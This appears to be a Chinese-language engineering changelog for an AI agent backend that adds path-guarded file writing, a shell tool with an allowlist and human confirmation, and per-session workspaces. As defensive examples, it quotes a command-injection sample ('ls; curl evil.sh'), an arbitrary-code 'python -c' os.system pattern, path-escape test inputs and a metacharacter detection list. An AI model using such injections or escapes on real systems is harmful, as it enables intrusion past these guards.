结论有两条，都写进契约 §3.9：**不许**把 SDK 的 `write`/`edit` 暴露给模型；写入能力只能由我们自己的 MCP 服务器提供，路径校验也在那里。**"完全权限"暂不上线**：它只能靠 `bash`，而 Windows 上 SDK 的 `bash` 走 Git bash，在当前沙箱里起不来（`couldn't create signal pipe, Win32 error 5`）——宁可少一档，也不上线一个名字说"完全"、实际跑不起来的档位。

### 0.17.2 形态：第二个维度，表仍在 `backend/app/modes.py`

* `permission ∈ {read, write}`，**省略 = `read`**（写权限永远要前端明说，不能靠省略拿到）；未知值 **422**；
* `write` 在模式基线之上**追加** MCP 服务器 `fs`（`read` 一字不加，工具面与 v1.8.2 完全一致）；`modes.spec_for(mode, permission)` 是唯一出口，表里只存只读基线，权限靠 `with_permission()` 叠加——不把每个组合写两遍；
* 提示词：`write` 追加一段（两个工具名、调用形状 `{"action":"call","server":"fs",...}`、**边界在仓库根**、越界码 `fs_outside_root`、根外没有替代写法），`read` 追加一句诚实的"没有任何写能力，改文件要开新会话"；
* **会话内不可变**：同会话换 permission → `409 permission is fixed for this session; start a new session to switch`（与 mode 同款，只是由 `SessionPermissionConflict` 承载，因为文案不同）；
* 台账：`permission` 和 `mode` 一样**只在建行时写**；历史行缺这个键 → 回落 `"read"`。那 145 条会话建于写入能力存在之前，"read" 是关于它们的**真话**；猜成 `write` 等于给历史会话偷偷升权。

### 0.17.3 `backend/mcp/fs_server.py`：路径规则就是它的全部价值

* **根** = `FS_WRITE_ROOT`。`mcp_config.render_mcp_config()` 渲染 `.mcp.json` 时把仓库根的绝对路径写进 `fs` 的 `env`（`{"FS_WRITE_ROOT": "<仓库根>"}`，`.mcp.json` 的 `env` 是额外注入，见 sdk-notes §20）；没注入时 fs_server 按自己的位置反推 `parents[2]` = 仓库根。两条路得到同一个目录，**都不依赖 cwd**。
* **三步判定**：`root.resolve()` → `(root / path).resolve()` → 必须 `is_relative_to(root)`。`resolve()` 会跟随符号链接与 Windows junction，所以"绝对路径指向根外""`..` 逃逸""根内软链指向根外"在同一步就被解出来，被**同一条**判定拒绝——它们本来就是同一件事，不该有三套代码三条边界。
* **错误码**（全部 `isError:true` + JSON `{"ok":false,"error":{"code","message"}}`，与 `search_server.py` 同口径，**不是一行裸字符串**）：`fs_invalid_path`（空/非字符串/NUL）、`fs_outside_root`（三种越界）、`fs_is_directory`、`fs_too_large`（>1MB，**结构化报错，绝不静默截断**）、`fs_exists`、`fs_not_found`、`fs_no_match`、`fs_bad_args`、`fs_io_error`。
* **落盘**：同目录 `.part` + `os.replace` 原子替换。`fs_edit` 逐条 `replace(oldText, newText, 1)`；任何一条 `oldText` 找不到就**整次失败、文件一个字节都不改**（先算后写，不是边改边写）。

### 0.17.4 一处越出原定文件清单（必须留档）

`backend/app/sessions.py` 加了三个小东西：`SessionEntry.permission`（默认 `read`）、`SessionPermissionConflict`、`get_or_create(..., permission=)`。绕不开：`/state` 要回这个字段、409 要在"建会话的临界区"里判，而这正好就是 mode 机制所在的那个文件。替代方案（在 `main.py` 里挂影子字典记 session→permission）会让"一个会话的权限"出现两个事实来源，且重建会话时会漂移——所以选了改这一个文件，改动只有 3 处、都在 mode 旁边。

### 0.17.5 本机验收证据（2026-12-01）

* `cd backend && python -m pytest` → **570 passed**（基线 516 + 新增 54：`tests/test_fs_guard.py` 42 条 + `tests/test_modes.py` 新增 12 条）。
* `python scripts/verify_fs_guard.py` → **退出码 0**（真子进程 + 真 MCP stdio 帧，工作区 `.verify-fs-guard/` 自建自清）。根内 `fs_write`/`fs_edit` 成功且磁盘字节一致；四条越界各一条，返回原文：

```
① 绝对路径落在根外
   {"code": "fs_outside_root", "message": "拒绝写入仓库根之外的路径：'…\\.verify-fs-guard\\run-f3c15008\\outside\\abs_escape.txt' 解析为 …\\outside\\abs_escape.txt，不在 …\\root 之内。只允许在仓库根之内创建/修改文件。"}
② `../` 逃逸（../outside/dotdot_escape.txt）
   {"code": "fs_outside_root", "message": "拒绝写入仓库根之外的路径：'../outside/dotdot_escape.txt' 解析为 …\\outside\\dotdot_escape.txt，不在 …\\root 之内。只允许在仓库根之内创建/修改文件。"}
③ 符号链接逃逸（根内 junction junction_out -> 根外）
   {"code": "fs_outside_root", "message": "拒绝写入仓库根之外的路径：'junction_out/via_link.txt' 解析为 …\\outside\\via_link.txt，不在 …\\root 之内。只允许在仓库根之内创建/修改文件。"}
④ overwrite=false 撞已有文件 keep.txt
   {"code": "fs_exists", "message": "keep.txt 已存在，且本次 overwrite=false；没有覆盖它。"}
```

  四条全被拒、根外目录事后为空（一次都没落盘）；被拒的 `overwrite=false` 也没有改动原文件（`keep.txt` 仍是 `原内容`）。
* 真机（uvicorn 临时端口 8131，`AGENT_MODE=fake`，独立 `SESSION_DIR`/`MCP_CONFIG_PATH`）：
  * `permission=write` 会话 `s-e6fda021` → `GET /agent/{sid}/state` = `{"mode":"work","permission":"write","mcp_servers":["ask","agents","cordis","search","fs"]}`；此刻磁盘 `.mcp.json` 同样含 `fs`，其 `env` = `{"FS_WRITE_ROOT":"C:\\\\Users\\\\…\\\\super agent"}`；
  * `permission=read` 会话 `s-a3572576` → `{"permission":"read","mcp_servers":["ask","agents","cordis","search"]}`（无 `fs`）；省略 permission 的会话 `s-8e8f01eb` 同样是 `read`；
  * `permission=admin` → **422** `{"detail":"permission must be one of ['read', 'write'], got 'admin'"}`；
  * 同会话 `read → write` → **409** `{"detail":"permission is fixed for this session; start a new session to switch"}`；
  * `GET /sessions` 三行分别回 `read/read/write`。

**已知边界**：`fs` 只写文本文件（非 UTF-8 → `fs_io_error`）；"完全权限"与 `bash` 一档仍缺席，理由见 §0.17.1。

### 0.17.6 三条定稿（复核后追加，v1.8.3 收尾）

**① `chat + write` → 422 拒绝，不降级、不靠提示词。** 上一版让 `chat+write` 落成一个 `("ask","fs")` 的 spec，再用 `_CHAT_WRITE_NOTE` 在提示词里解释"chat 说的没有读写文件指的是 read/ls/grep/find"——这是拿**提示词当门禁**，让被约束的对象（模型）去遵守约束，正是这一轮在反复修的错误。现在门在门控表里：`modes.with_permission()` 遇到 `CHAT + WRITE` 抛 `ModePermissionConflict`（消息常量 `WRITE_IN_CHAT_MESSAGE`），`POST /agent/stream` 解析 spec 时接住它 → **422**，detail 就是 `chat mode does not support write permission; use mode=work`；`_CHAT_WRITE_NOTE` 删除，`spec_for("chat","write")` 这条路径不存在（任何调用方，包括直接渲染 `.mcp.json` 的，撞的都是同一道墙）。
真机原文：`POST /agent/stream {"prompt":"你好","mode":"chat","permission":"write"}` → **422** `{"detail":"chat mode does not support write permission; use mode=work"}`；同 body 改 `permission=read` → **200**，`/state` = `{"mode":"chat","permission":"read","mcp_servers":["ask"]}`，且被拒的请求一个会话都没建。

**② `fs_edit` 换行宽容：归一匹配 + 按文件主风格回写。** 原因：Windows 上文件多为 CRLF 而模型写 `\n`，字节级精确匹配会退化成"看起来一字不差却 `fs_no_match`"的高频坑。规则三步（实现见 `do_edit` docstring，不许多做）：

1. 查找：文件内容与每一条 `oldText`/`newText` 先归一成 `\n`（只归一 `\r\n`；孤立 `\r` 原样保留）；
2. 回写：按**文件原有主换行风格**还原（CRLF 严格多于裸 LF → CRLF，打平按 LF）；
3. 混合换行文件：归一后**统一成主风格**（未被编辑的行也可能被换行风格覆盖）。选"统一"而不是"逐行沿用原风格"——后者要在编辑后重新对齐逐行风格，错位一次就把整个文件的换行搞乱；统一至少幂等可预测。
   找不到时仍是 `fs_no_match`，但 message 明说"已按 CRLF/LF 归一后仍找不到；请确认 oldText 与文件内容逐字一致——除换行符以外"，免得模型继续猜是换行问题（失败时文件零改动不变）。
   真机两条（真 stdio 帧）：CRLF 文件 `b"line1\r\nline2\r\nline3\r\n"` + `oldText="line1\nline2\n"` → `{"ok":true,"edits":[{"index":0,"occurrences":1}]}`，写回 `b'lineX\r\nlineY\r\nline3\r\n'`；LF 文件 `b"a\nb\nc\n"` + `oldText="a\r\nb"` → ok，写回 `b'A\nB\nc\n'`。

**③ `fs_write` 的父目录：不存在就自动建**（`mkdir(parents=True)`），返回体的 `created` 只描述目标文件。已写进模块 docstring、`fs_write` 的工具描述（模型看得到）与测试 `test_write_creates_missing_parent_directories`；真机 `{"path":"no/such/dir/f.txt"}` → `{"ok":true,"created":true}` 且目录真的建出来了。选自动建的理由：仓库里新建模块必然遇到"目录还没有"，报错只会逼模型先猜一个不存在的建目录工具。

**复核后证据（2026-12-02，本机）**：`cd backend && python -m pytest` → **577 passed**（上一轮 570 + 新增 7：`test_modes.py` 2 条——门控表拒绝 `chat+write`、接口 `chat+write → 422` 且 `chat+read` 正常；`test_fs_guard.py` 5 条——父目录自动建、CRLF 文件+LF oldText、LF 文件+CRLF oldText、混合换行统一主风格、`no_match` 文案提到 CRLF/LF。上一轮那条 chat+write 的旧断言同时改成"必须拒绝"）；`python scripts/verify_fs_guard.py` → **退出码 0**，四条越界原文与 §0.17.5 一致（结论未变）。

**顺手发现的一处遗留（本轮边界外，未改）**：`mcp_config.write_mcp_config()` 的 `tempfile.mkstemp(...)` 在 `try` 之外——`MCP_CONFIG_PATH` 指向一个**尚不存在**的目录时，它抛 `FileNotFoundError` 直接把后端启动打断（真机实测：`Application startup failed. Exiting.`），而这个函数的契约是"失败返回 None，不抛"。修法是把 mkstemp 挪进 try 并对该 OSError 返回 None；本轮文件边界不含 `mcp_config.py`，留档待办。

## 0.18 历史会话读不出来 + fake 冒充调工具：两处"看起来坏了"改成说真话

两个都是用户实测出来的，不是推测：①历史会话点了就 `404 session not found`；②不管发什么，界面都显示一次 `read` 工具调用。两者其实是同一类毛病——**实现比真相更确定地撒谎**。

### 0.18.1 `/messages` 三级兜底：台账不是历史的唯一入口

实测（2026-12-02，本仓库 `.sessions`）：`index.json` 155 行，`.sessions/<mode>/<ts>_<sid>.jsonl` 165 个（顶层 `.sessions/*.jsonl` 为 0），活会话 `s-5c426d58` 正常；`s-23ceeeeb`/`s-6880df72` 直接 404。原因在 `main.py`：`runtime.store.get(sid)` 取不到就 `404 session not found`，**根本没看磁盘**，所以"行被清掉/台账丢了"和"你 id 打错了"给的是同一句话。

现在的查找顺序（`sessions.py` 的注册表路径与 `store.get` 命中的读文件路径**一字未动**）：

1. registry 里有活会话 → 现有 live 路径；
2. `store.get(sid)` 命中 → 读 `session_file`（文件不在磁盘仍是 `409 session file missing`，语义不变）；
3. 都没命中 → `session_store.find_transcript()` 在 `SESSION_DIR` 下按文件名后缀 `_{sid}.jsonl` 找：**只扫本层 + 一层子目录**（SDK 的形状是 `<SESSION_DIR>/<encoded-cwd>/<ts>_<id>.jsonl`），命中就照常读，多个命中取 mtime 最新的一个；匹配是文件名 `endswith` 而不是 glob，`fs_` 之类带分隔符的 id 直接返回 None，越界/注入不成立。找不到才 404，且换成可区分的 body：

```json
{"detail": "transcript missing", "reason": "session_row_and_file_missing"}
```

保持 404 语义（资源确实不在了），但"记录没了"和"参数错了"不再共用一句话。用 `JSONResponse` 直出而不是 `HTTPException(detail=...)`，否则 FastAPI 会包成 `{"detail":{"detail":...}}` 这层多余的嵌套。

### 0.18.2 `/sessions` 每行一个 `transcript: bool`

`visible()` 原本把"行还在、jsonl 没了"的行**整行藏掉**——用户看到的是会话凭空消失，而不是"记录被清理了"。现在 `GET /sessions` 走新增的 `SessionStore.listed()`（全部行，仍按 `updated_at` 新→旧），每行多一个 `transcript`：`session_file` 指向的文件还在 = `true`，否则 `false`，前端据此显示"记录已被清理"。`visible()` 原样保留（它回答的是"哪些能重开"，不是"用户记得哪些"）；`SESSION_PERSIST=0` 那条无台账分支给诚实的 `false`（没有行指向任何文件）。契约由用户更新，此处只实现。

### 0.18.3 fake 不再假装调工具

旧 `fake_session.py` **每轮固定**发一次 `read`（`toolcall_start`/`tool_execution_start`，`args` 写死 `docs/sse-contract.md`）+ 固定文本 `（fake）收到：…（fake）工具结果已收到。`，`sse-contract.md` 和用户说的话毫无关系——UI 上就成了"发句你好也去读文件"。改两条，SSE 事件类型/字段一个没动：

* 文本回声用户原话并自报家门：`【fake 模拟】收到：<prompt 前 60 字>；本机未调用真实模型。`（空行折叠、截断到 60 字）；
* 工具调用改成**条件触发**：只有 prompt 里出现工具意图词（`读/打开/看/查看/查找/搜索/列出/列一下/找` + `write/read/open/grep/find/ls/cat/search/list/fs_`，名单与理由写在 `TOOL_INTENT_WORDS` 注释里）才发那一次 `read`；否则只回文本，`agent_settled` 正常收尾。工具结果后的尾句同时改成 `（fake 模拟）工具结果已收到，内容为脚本化回放。`

### 0.18.4 证据（2026-12-02，本机）

* `cd backend && python -m pytest` → **600 passed**（基线 577 + 新增 23：新文件 `tests/test_messages_lookup.py`）。新增覆盖：registry 命中、`store` 命中读文件、`store` 未命中但磁盘有 `*_{sid}.jsonl`（子目录与 `SESSION_DIR` 顶层各一条）、后缀不模糊匹配（`_s-1a2b.jsonl` 不顶 `s-1a2b3c4d`）、两者都没有 → 404 且 body 就是新的两键文案、`/sessions` 的 `transcript` true/false、`SESSION_PERSIST=0` 下为 false、fake 普通问候无 `toolcall_start`、带"读一下"恰好一次、11 个意图词逐条参数化、SSE 端到端只见 `tool_start`/`tool_end` 于工具意图那一轮。
* 三处**旧断言随行为改写**（都在 `backend/tests/**` 内）：`test_history.py::test_sessions_are_sorted_newest_first_and_dead_rows_are_flagged`（原 `..._missing_files_are_skipped`，现期望 `s-gone` 第一行、`transcript=False`）；`test_endpoints.py` 两条把 prompt 从 `你好`/`hi` 换成带"读"的句子——它们测的是事件形状，不是"fake 一定调工具"。
* 真机（`uvicorn` 端口 8022，沿用仓库真实 `.sessions`，`SESSION_RETENTION_DAYS=0` 免自动清理；只读探测，未改用户数据）：

```
s-5c426d58 -> 200 messages= 2 ['user', 'assistant']
s-23ceeeeb -> 404 {"detail":"transcript missing","reason":"session_row_and_file_missing"}
s-6880df72 -> 404 {"detail":"transcript missing","reason":"session_row_and_file_missing"}
rows listed = 155 transcript true = 155 false = 0
```

* 真机（`uvicorn` 端口 8023，独立 `SESSION_DIR`，`AGENT_MODE=fake`）走完整投递①：造会话 `s-e80e6837` → 从 `index.json` 删行、保留 jsonl → 重启实例（清空 registry）→ `GET /agent/s-e80e6837/messages` = **200**，两条消息原样读出（`帮我读一下 docs/sse-contract.md` / `【fake 模拟】…`）→ 删掉 jsonl 再请求 = **404** `{"detail": "transcript missing", "reason": "session_row_and_file_missing"}`；另造一条指向不存在文件的台账行 → `/sessions` 同时给出 `s-f46c63fa transcript=true` 与 `s-gone1111 transcript=false`。
* fake 两段对照（同一实例，`POST /agent/stream`）：

```
--- 普通问候「你好，你是谁」
events : session delta done
tools  : 0 tool_start, 0 tool_end
text   : 【fake 模拟】收到：你好，你是谁；本机未调用真实模型。

--- 「帮我读一下 docs/sse-contract.md」
events : session delta tool_start tool_end delta done
tools  : 1 tool_start, 1 tool_end
text   : 【fake 模拟】收到：帮我读一下 docs/sse-contract.md；本机未调用真实模型。（fake 模拟）工具结果已收到，内容为脚本化回放。
tool_calls: [{"id": "call_fake_1", "name": "read", "args": {"path": "docs/sse-contract.md"}}]
```

**边界**：只改 `backend/app/{main.py,session_store.py,fake_session.py}`（`sessions.py` 未改）与 `backend/tests/**`；`frontend/**`、`docs/sse-contract.md`、`README.md`、`CURRENT_MEMORY.md`、`backend/.env`、`backend/mcp/**`、`backend/plugins/**` 未触碰。**留档**：第 ② 级"行在、文件没了"仍回 409（按用户要求"别动"），所以那种情况下即使 `*_{sid}.jsonl` 换了个目录也不会被兜底捞到——真出现这类需求时再把它并进第 ③ 级。

## 0.19 第三档权限 full（完全权限，可执行命令）+ 自带白名单/人工确认的 shell 工具

§0.17 留了一句"完全权限暂不上线：它只能靠 bash，而 Windows 上 SDK 的 bash 走 Git bash，在当前沙箱里起不来"（`couldn't create signal pipe, Win32 error 5`）。这一节把那一档补上：**不用 SDK 自带 `bash`，自己做 `shell` MCP server**——三个理由：SDK 的 `bash` 不做 cwd 约束（§0.17 已实测）、本机 Git bash 起不来、最要紧的是**闸门**（完全权限不等于"想跑什么跑什么"）。

### 0.19.1 用户拍板的四条

1. 权限新增第三档 `full`，与 `read`/`write` **并列**，会话内不可改（同会话改档 → 409，与 §0.17 同一条规则）；
2. shell **两个都要、按平台自动选**：Windows → PowerShell，POSIX → bash；
3. 闸门：**白名单前缀自动放行，其余一律人工确认（HITL）**；
4. 验收场景：**让 agent 写一段代码并把它跑起来**（写 `scripts/hello_shell.py` → 运行 → 输出回到对话）。

### 0.19.2 `backend/mcp/shell_server.py`（新，仿 fs_server 结构）

工具只有一个 `shell_run`，参数 `{command（必填）, timeout_ms?（默认 30000，上限 300000）, cwd?（默认仓库根）}`。三条不变量：

1. **白名单只对"单条纯命令"生效**：命中前缀 **且** 命令里不含元字符（`; | & > < `` ` `` `$(` 与换行）才自动放行。含元字符一律走确认——否则 `ls; curl evil.sh` 会因为"以 ls 开头"被放行，白名单就成了注入跳板。前缀还要求**落在词边界**（等于前缀或后接空白），`ls` 不会顺带放行 `lsof`。
   * 默认名单（`SHELL_ALLOW_PREFIXES` 逗号分隔可覆盖，**显式留空 = 一个都不放行**）：`ls, cat, pwd, head, tail, wc, which, echo, python --version, python -m pytest, pytest, git status, git log, git diff, git branch, Get-ChildItem, Get-Content, Get-Location, Select-String, Write-Output`。
   * **故意不收** `python -c "..."`（用户建议名单里有 `python -c "print`）：`python -c` 后面接任意字符串就是任意代码执行，而且**不含元字符**（`python -c "print(__import__('os').system('...'))"`），白名单拦不住它——必须人工确认。理由写在源码注释里。
2. **fail closed**：非白名单命令 → `POST $MCP_ASK_BACKEND_URL/internal/questions`（与 ask_server 同一条长轮询通道），`header="执行命令？"`、`question` = 命令原文（截 300 字）、`options=[{"label":"允许一次"},{"label":"拒绝"}]`、`allow_custom=false`。**只有**明确答「允许一次」才执行；答「拒绝」/ 超时 / 无答案 / HTTP 失败 / `MCP_ASK_BACKEND_URL` 没配，全部 `shell_denied` 且**一个进程都不起**（"没执行"是可验证的：单测断言 runner 一次都没被调用）。
3. **超时杀进程树**：Windows `taskkill /T /F /PID`，POSIX `os.killpg(SIGKILL)`（`start_new_session=True`）；`timed_out=true` + `exit_code=null` + `error.code=shell_timeout`。只杀壳进程会留下握着重定向管道的孙进程——所以判据是**耗时**：子进程还活着的话 `communicate()` 会一直等到它自己结束（20s），"1~3 秒就返回"本身就是它死了。

输出：stdout/stderr **各自**截到 32 KB，截断带 `…[truncated N bytes]` 标记（模型必须看得出"这不是全部"）。错误全部 `isError:true` + `{"ok":false,"error":{"code","message"}}`，码：`shell_bad_args / shell_cwd_outside / shell_spawn_failed / shell_timeout / shell_denied`。cwd 校验与 `fs_server.resolve_target` 同源（`resolve()` + `is_relative_to(root)`，越界/软链逃逸/`..` 同一个出口）。每次调用往 stderr 写一行 JSONL trace（`run` / `result` / `confirm_request` / `confirm_response` / `refused`）。`SHELL_BIN` 覆盖可执行文件（换壳/测试）。

### 0.19.3 三档接线（`backend/app/{modes,mcp_config,session_store,main}.py`）

* `PERMISSIONS = ("read", "write", "full")`，`DEFAULT_PERMISSION` 仍是 `read`（执行权限绝不能被省略拿到）；`normalize_permission` 接受 `full`；台账里旧行（没有 `permission` 键）仍回落 `read`，读侧不回头改写历史行。
* `spec_for(mode, "full")` = `write` 的**超集**：`mcp_servers` 里 `fs` 与 `shell` 同时在（work → `ask,agents,cordis,search,fs,shell`；outbound 再带 `voice`），SDK 工具面不变；提示词 = 原模式提示词 + `_WRITE_PROMPT` + `_SHELL_PROMPT`（写清"可执行命令 / 白名单自动放行 / 其余弹确认 / cwd 默认仓库根 / 被拒不许换写法重试"，因为模型只看得见 `mcp` 这一个网关工具，不点名它就猜不到 `shell_run`）。
* `chat + full` → **422** `ModePermissionConflict`，detail 与 write 同句式：`chat mode does not support full permission; use mode=work`（能被执行命令的纯对话会话不存在）。
* `mcp_config` 注册 `shell` server（绝对解释器 + `backend/mcp/shell_server.py`），注入 env `{"SHELL_ROOT": 仓库根, "MCP_ASK_BACKEND_URL": ask_backend_url()}`（未配时回落 `http://127.0.0.1:8000`，与 ask_server 的默认一致）。`requestTimeoutMs = 900_000`：必须**大于**一次确认可能的等待——阶梯是 后端问题 TTL 300s < `shell_server` HTTP 等待 540s，再加一条命令自身的上限 300s = 840s < 900s；给短了，SDK 会在用户还在想的时候先把调用判死。
* `/state` 与 `/sessions` 的 `permission` 字段原样带 `full`（现有代码已回字段，本档只多一个合法值 + 常量/注释更新）。

### 0.19.4 测试与真机证据

* `cd backend && python -m pytest` → **646 passed**（基线 600 + 新增 46：`tests/test_shell_guard.py` 38 条 + `tests/test_modes.py` 的 full 段 8 条），全绿。**注意跑之前要设 `NO_PROXY`**（见下条环境事实），否则 `tests/test_endpoints.py::test_mock_mode_runs_the_real_sdk` 会红。
* **环境事实（不是本档的 bug，但会咬住任何"真模型/真 SDK"的验收）**：这台机器开着系统代理 `ProxyEnable=1 / ProxyServer=127.0.0.1:10090`，SDK 的原生 HTTP 客户端会走它并拿到 **HTTP 502 Bad Gateway**（回合里只有 3 次 `retry` 然后 `agent_settled`，一个 delta 都没有）。判据：*不含任何 app 代码* 的探针直接 `super_sdk.Session.create(...)` 也复现（连本地 `MockLLMServer` 一条请求都收不到），而同一台机器上 python `urllib` 直连 vLLM 200、经该代理 200（`curl.exe -x 127.0.0.1:10090` 却 502）。**解法：给后端进程设 `NO_PROXY=<主机列表>`**——必须是列表形式，`NO_PROXY='*'` 实测无效：`NO_PROXY=10.138.50.151,127.0.0.1,localhost` 之后 SDK 立刻能出字（`text_delta:'你好'`），`test_mock_mode_runs_the_real_sdk` 也转绿（646 passed）。这不是仓库配置项的问题：`backend/.env` 未改，建议由用户按需在启动环境里设（本档不擅自往 `.env` 写环境事实）。
* `python scripts/verify_shell.py`（真机，真 PowerShell，假后端按脚本答「允许一次」/「拒绝」）→ **ALL PASS**：

```
[PASS] 1. 白名单 `echo hello` 自动放行（无确认）
        rc=0 auto_approved=True stdout='hello\r\n' 确认请求数=0 duration_ms=588
[PASS] 2. 非白名单命令 → 确认 → 允许一次 → 执行
        rc=0 stdout='ok\r\n' header='执行命令？' options=['允许一次', '拒绝'] allow_custom=False duration_ms=1021
[PASS] 3. 答「拒绝」→ shell_denied 且没有副作用
        isError=True code=shell_denied out.txt_exists=False 确认请求数=1
[PASS] 4. `Start-Sleep 5` + timeout_ms=500 → 超时、<3s 返回、进程树已清理
        isError=True timed_out=True exit_code=None code=shell_timeout 耗时=0.62s 6s后标记文件存在=False
[PASS] 5. 100KB 输出 → stdout 截到 32KB 档并带 truncated 标记
        rc=0 stdout_bytes=32795 head_bytes=32768 标记=…[truncated 67234 bytes]
```

* **PowerShell 在这台机器上能从后端进程里起起来**（这是上一档卡住的那一点）：`verify_shell.py` 五条全部是真 PowerShell 子进程（`echo hello` rc=0、`Write-Output ok` rc=0、`Start-Sleep` 被 `taskkill /T /F` 收掉、100KB 输出被截到 32KB 档）；`shell_server` 的 trace 里能看到真实 argv0 = `powershell`。
* **真机 + 真模型验收（验收场景 ④"让 agent 写一段代码并把它跑起来"）**：`uvicorn` 端口 8033、`AGENT_MODE=real` / `provider=local` / `qwen3.8-27b` / `SESSION_PERSIST=0` / `MCP_ASK_BACKEND_URL=http://127.0.0.1:8033` / `NO_PROXY=10.138.50.151,127.0.0.1,localhost`，`POST /agent/stream {permission:"full"}`——SSE 原文（截关键行）：

```
[session] s-fded8220
[tool_start] mcp args={"action":"call","server":"fs","name":"fs_write","arguments":{"path":"scripts/hello_shell.py","content":"print('hello from shell_run')\n","overwrite":true}}
[tool_end]   mcp is_error=False preview={"ok":true,"path":"scripts/hello_shell.py","bytes":30,"created":true,...}
[tool_start] mcp args={"action":"call","server":"shell","name":"shell_run","arguments":{"command":"python scripts/hello_shell.py","timeout_ms":30000}}
[question] id=q-78f3df header='执行命令？' options=['允许一次','拒绝'] question='python scripts/hello_shell.py'
[answer]    -> 允许一次 {'ok':True,'question_id':'q-78f3df','answer':{'labels':['允许一次'],'custom':None}}
[tool_end]   mcp is_error=False preview={"ok":true,"command":"python scripts/hello_shell.py","cwd":"…\\super agent","exit_code":0,"timed_out":false,"duration_ms":604,"auto_approved":false,"stdout":"hello from shell_run\r\n","stderr":""}
[done] {"session_id":"s-fded8220","stop_reason":"settled"}
  --- assistant text ---
  两件事都完成了：1) fs_write — 成功创建 scripts/hello_shell.py（30 字节）… 2) shell_run — 执行 python scripts/hello_shell.py，exit_code 0，真实输出：hello from shell_run
```

  也就是说：写文件走 `fs`、执行走 `shell`、`python scripts/hello_shell.py` **不在白名单**（`python -c`/`python <脚本>` 都要人点头）所以弹了确认、点了「允许一次」才跑、`stdout` 的 `hello from shell_run` 原样回到对话里。

* **同一套真机上的"拒绝"场景**（第二个会话 `s-d0c30560`）：

```
[tool_start] mcp args={"action":"call","server":"shell","name":"shell_run","arguments":{"command":"echo x > C:\\…\\backend\\_e2e_side.txt"}}
[question] id=q-b0c54c header='执行命令？' options=['允许一次','拒绝'] question='echo x > …_e2e_side.txt'
[answer]    -> 拒绝 {'ok':True,'question_id':'q-b0c54c','answer':{'labels':['拒绝'],'custom':None}}
[tool_end]   mcp is_error=True preview={"ok":false,"error":{"code":"shell_denied","message":"用户没有批准这条命令（拒绝、超时或确认通道未就绪），命令没有执行。…"}}
副作用文件存在 = False
```

  带 `>` 元字符的命令即使前缀是白名单里的 `echo` 也走了确认；拒绝后 `shell_denied` 且文件没被创建。另有一次**无人应答**的对照（同一命令、不回答）：`shell_server` 的 trace 是 `confirm_request → 300s 后 confirm_response allowed=false → refused shell_denied`，即后端问题 TTL 到点超时也算拒绝，命令同样没执行。

**边界**：新增 `backend/mcp/shell_server.py`、`backend/tests/test_shell_guard.py`、`scripts/verify_shell.py`；改 `backend/app/{modes.py,mcp_config.py,session_store.py,main.py}`（后两个实质是常量/注释与既有逻辑的复用）、`backend/tests/test_modes.py`、`backend/.env.example`、本文件。**未触碰**：`frontend/**`、`docs/sse-contract.md`、`README.md`、`CURRENT_MEMORY.md`、`backend/.env`、`backend/plugins/**`、`backend/app/tools/**`、`backend/cordis/**`、`backend/app/sessions.py`。**留档**：①`shell_run` 不做沙箱隔离（这就是非白名单必须人工点头的原因），白名单里的 `python -m pytest` / `git branch` 会执行仓库内可恢复的破坏性动作（`git branch -D`、pytest 会 import 仓库代码），要更严就缩 `SHELL_ALLOW_PREFIXES`；②确认等待默认 540s、问题 TTL 默认 300s：人类想有更长的思考时间要同时调 `QUESTION_TIMEOUT_SECONDS` 与 `SHELL_ASK_HTTP_TIMEOUT_SECONDS`（并保持 < `requestTimeoutMs` 900s）。

## 0.20 会话级工作目录（workspace）+ 目录外访问申请权限（docs/plan-ui.md §7.5）

§0.17/§0.19 的 fs 与 shell 一直把"根"写死在**仓库根**：`mcp_config` 渲染 `.mcp.json` 时注入
`FS_WRITE_ROOT=<仓库根>` / `SHELL_ROOT=<仓库根>`。这一节把根换成**会话自己的工作目录**，并把"越界"
从"一律拒绝"改成"当场问用户、批准后本会话记住"。

### 0.20.1 ⚠️ 这一版的边界：**SDK 自带的读工具不受 workspace 约束**

**必须说清楚：`read` / `ls` / `grep` / `find` 是 SDK 自带工具，不受我们的 workspace 约束，也不由我们控制**
（§0.17.1 已实测：SDK 对 `read` 完全不做 cwd 校验，读 `C:\Windows\win.ini` 成功）。所以：

* "目录外访问要申请权限"在**这一版只覆盖我们自己的工具**：`fs_write` / `fs_edit` / `shell_run`；
* **读类工具仍然能读任意路径**——模型读一个 workspace 外的文件不会弹任何确认，也不会失败；
* 因此**不许**在提示词里写"你不能读工作目录外的文件"这种假话。现在 `_WRITE_PROMPT` 反过来主动
  说明这一点（"fs 只管写入：read/ls/grep/find 这些读工具不受工作目录约束，所以不要声称
  「工作目录外的文件我读不到」"），`_SHELL_PROMPT` 同理写明"命令本身不做沙箱隔离"；
* 要真把读也管住，得让模型改用我们自己的 `fs_read` 之类工具（或换掉 SDK 的工具面）——那是**另一项**，
  本轮没做（委托方明确要求"先别做，报回来另开一项"）。

### 0.20.2 workspace 是会话属性，会话内固定

| 位置 | 变化 |
|---|---|
| `POST /agent/stream` | 新增 `workspace: str \| null`（绝对路径；省略/空白 = 仓库根）。校验 `workspace_from_request()`：非绝对路径 → 422 `workspace must be an absolute path, got '…'`；不存在 → 422 `workspace does not exist: <abs>`；是文件 → 422 `workspace is not a directory: <abs>`。归一化 = `Path(...).resolve()` |
| 同会话换 workspace | **409** `{"detail":"workspace is fixed for this session; start a new session to switch"}`（`SessionWorkspaceConflict`，与 mode/permission 同款；判定顺序 mode → permission → workspace） |
| `sessions.SessionEntry` | 新增 `workspace: str = DEFAULT_WORKSPACE` |
| `session_store` | 新增 `DEFAULT_WORKSPACE`（= `ROOT_DIR`）、`coerce_workspace()`、`entry_workspace()`、`normalize_workspace()`；台账行 `workspace` **只在建行时写**（与 `mode`/`permission` 一样），**旧行缺这个键 → 回落仓库根**（那些会话本来就是以仓库根建立的，这是真话，不是猜）；读侧不回头改写历史行 |
| `GET /agent/{sid}/state` | 多一个 `workspace` |
| `GET /sessions` | 每行多一个 `workspace`（`SESSION_PERSIST=0` 的活会话分支同样给） |

`Session.create(cwd=workspace)`：`_create_session(..., workspace=)` → `_spawn_session(..., workspace=)` →
`kwargs["cwd"] = workspace or settings.cwd`（`settings.cwd` 留给"读历史 transcript"和子智能体那两条路径）。

### 0.20.3 fs / shell 的根跟着 workspace 走

* `mcp_config.render_mcp_config(mode=, permission=, workspace=)`（`render_mcp_config_text` /
  `write_mcp_config` 同步加 `workspace`）→ `fs` 的 `env.FS_WRITE_ROOT = workspace`，`shell` 的
  `env.SHELL_ROOT = workspace`。**两个 server 各用自己那个已有的变量名装同一个目录**，不新造第二个名字
  （多一个名字就多一处能漂的地方）。
